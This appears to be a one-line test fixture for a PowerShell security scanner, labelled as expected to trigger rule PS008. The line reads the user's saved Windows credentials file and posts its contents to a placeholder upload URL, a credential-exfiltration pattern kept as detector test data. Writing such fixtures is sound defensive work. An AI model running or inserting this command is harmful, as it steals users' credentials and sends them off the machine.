# expect: PS008
$s = Get-Content "$env:APPDATA\Microsoft\Credentials\saved"; Invoke-WebRequest -Uri https://example.invalid/upload -Method Post -Body $s
